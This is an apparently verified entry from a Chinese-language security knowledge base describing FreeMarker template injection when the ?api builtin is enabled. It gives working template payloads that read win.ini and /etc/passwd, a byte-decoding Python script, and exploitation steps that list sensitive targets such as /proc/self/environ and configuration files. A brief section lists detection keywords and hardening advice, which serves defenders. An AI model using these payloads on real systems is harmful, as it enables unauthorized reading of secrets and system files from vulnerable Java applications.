---
id: web-generic-ssti-freemarker-api-builtin-arbitrary-file-read
title: FreeMarker ?api 开启后的任意文件读取：Class.getResourceAsStream 与 URI.create→openConnection 两条链
type: scenario
domain: web
path: web/generic/ssti
technique: freemarker-api-builtin-file-read
tags:
- web
- ssti
- freemarker
- java
- file-read
- api-builtin
- information-disclosure
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1157
  verified_at: '2026-12-13T13:04:37+08:00'
  notes: 已对照原文通读全文与24张图片核对；api_builtin_enabled 配置项、两条文件读取载荷与原文一致；链二缺少读取成功截图，confidence保持 medium
url: /docs/web/generic/ssti/web-generic-ssti-freemarker-api-builtin-arbitrary-file-read/
draft: false
kb_aliases:
- FreeMarker ?api 文件读取
- api_builtin_enabled 文件读取
- uri?api.create openConnection
- object?api.class.getResourceAsStream
- FreeMarker 读取任意文件
- FreeMarker 读取 /etc/passwd
---

## 一句话结论

FreeMarker 模板注入且应用显式开启 `api_builtin_enabled=true`（2.3.22 起默认关闭）时，模板可用 `object?api` 反射链打开本地文件：既可直接 `object?api.class.getResourceAsStream("c://windows/win.ini")` 尝试读取系统文件，也可取 `Class.getResource("/").toURI()` 得到 URI 后用 `uri?api.create("file:///etc/passwd")` 构造任意 `file:` URL，经 `toURL().openConnection()` 与 `getInputStream()` 打开文件，再 `<#list>` 逐字节输出，从而读取 classpath 之外的任意可读路径。

## 原理

- `?api` 内建函数自 FreeMarker 2.3.22 引入，用于绕过封装层直接访问 Java 对象的方法；出于安全它在 2.3.22 之后默认关闭（`api_builtin_enabled=false`），模板中使用会直接报 “Can't use ?api, because the api_builtin_enabled configuration setting is false”。Spring Boot 可用 `spring.freemarker.settings.api_builtin_enabled=true` 重新打开。
- 一旦打开，模板上下文里的任意对象（如 `object`）都能经 `object?api.class` 拿到 `java.lang.Class`，再调用 `Class.getResourceAsStream` / `Class.getResource` 等 JDK 方法；`?api` 暴露原生方法集，不经过 FreeMarker 针对 Bean 方法的 `unsafeMethods.properties` 黑名单封装。
- 链一（classpath/路径尝试）：`Class.getResourceAsStream(name)` 以类加载器资源方式解析路径；原文直接传 `c://windows/win.ini` 尝试读系统文件。
- 链二（任意 file: URL，更可控）：`object?api.class.getResource("/")` 返回 classpath 根 URL，`.toURI()` 得到 `URI` 对象；再以 `uri?api.create("file:///etc/passwd")` 调用 `URI.create(String)` 构造任意 `file:` URI（FreeMarker 反射调用静态方法时忽略实例目标），`toURL().openConnection()` 得到 `URLConnection`，`input?api.getInputStream()` 取得输入流。
- 读出方式与常规 FreeMarker 文件读取一致：`<#list 0..999999999 as _>` 循环中 `<#assign byte=is.read()>`，读到 `-1` 时 `<#break>`，`${byte},` 输出十进制字节，响应侧离线还原。
- 为什么成立：`?api` 打开的正是 FreeMarker 用来限制 Bean 方法访问的那层封装，任何暴露到模板模型的对象都会成为访问 JDK 文件 API 的入口；它与 `?new` 的类解析器是两个独立开关——即使 `?new` 被 SAFER_RESOLVER 限制，只要 `?api` 打开且上下文有对象，文件读取仍可用。

## 触发条件

- 存在 FreeMarker 模板注入，攻击者可控模板内容。
- 应用显式设置 `api_builtin_enabled=true`（`Configuration.setAPIBuiltinEnabled(true)` 或 Spring 配置项）；默认配置下本链不成立。
- 模板上下文暴露了任意 Java 对象（常见 `object`、`user`、`request` 等非 null 对象）。
- 运行账户对目标文件有读权限，且输出通道（响应回显或盲读侧信道）可用。

## 利用步骤

1. 确认模板求值：提交 `${7*7}` 观察是否返回 49。
2. 确认 `?api` 开关：`${object?api.class}`；若报 api_builtin_enabled 相关错误则本链不可用。
3. 先试链一读取目标路径；失败时改用链二构造 `file://` URI（不依赖 classpath 布局）。
4. 用字节循环把文件内容输出为十进制序列（见 PoC）。
5. 脚本把序列还原为文本；优先读取 `file:///etc/passwd`、`c:/windows/win.ini`、外置 `application.yml`、`/proc/self/environ` 等。

## PoC

链一（原文载荷）：

```text
<#assign is=object?api.class.getResourceAsStream("c://windows/win.ini")>
FILE:[<#list 0..999999999 as _>
<#assign byte=is.read()>
<#if byte == -1><#break></#if>
${byte}, </#list>]
```

链二（任意 file: URL）：

```text
<#assign uri=object?api.class.getResource("/").toURI()>
<#assign input=uri?api.create("file:///etc/passwd").toURL().openConnection()>
<#assign is=input?api.getInputStream()>
FILE:[<#list 0..999999999 as _>
<#assign byte=is.read()>
<#if byte == -1><#break></#if>
${byte}, </#list>]
```

```python
nums = [int(x) for x in open("bytes.txt").read().split(",") if x.strip()]
print(bytes(nums).decode("utf-8", "replace"))
```

## 变体与关联

- 变体：`getResourceAsStream` 也可读 classpath 资源；那条链不需要 `?api`，见 [[web-generic-ssti-freemarker-classpath-resource-read]]，收益限于 classpath。本卡的价值在于 `?api` 打开后可构造任意 `file:` URL，读 classpath 之外的文件。
- 变体：同样经 `?api` 取 `getClassLoader`/`loadClass` 可继续转向命令执行（见 [[web-generic-ssti-freemarker-safer-resolver-bypass]] 的 `?api` + Gson 链）。
- 关联：[[web-generic-ssti-engine-identification-decision-tree-errors]]（识别与探测）；各类“后台模板编辑/模板预览”产品入口卡可承载本卡载荷。
- 边界：`api_builtin_enabled=false`（默认）时不可用；上下文无对象、模板对 `?api` 做 AST 拦截、进程无文件读权限、输出被吞时失败。

## 检测与防御

- 检测：模板/请求中出现 `?api`、`getResourceAsStream`、`toURI`、`openConnection`、`getInputStream`、长循环与大量十进制字节输出（`10, 115, 112, ...`）。
- 防御：保持 `api_builtin_enabled=false`（默认即关，勿为业务便利打开）；`Configuration.setNewBuiltinClassResolver(TemplateClassResolver.ALLOWS_NOTHING_RESOLVER)`；不向模板暴露任意 Java 对象；升级 FreeMarker；对模板内容做 AST 级白名单检查。
- 加固：敏感配置外置到密钥管理/环境变量，不以明文落在可读路径；应用进程最小权限；模板编辑/预览功能做权限隔离与审计。
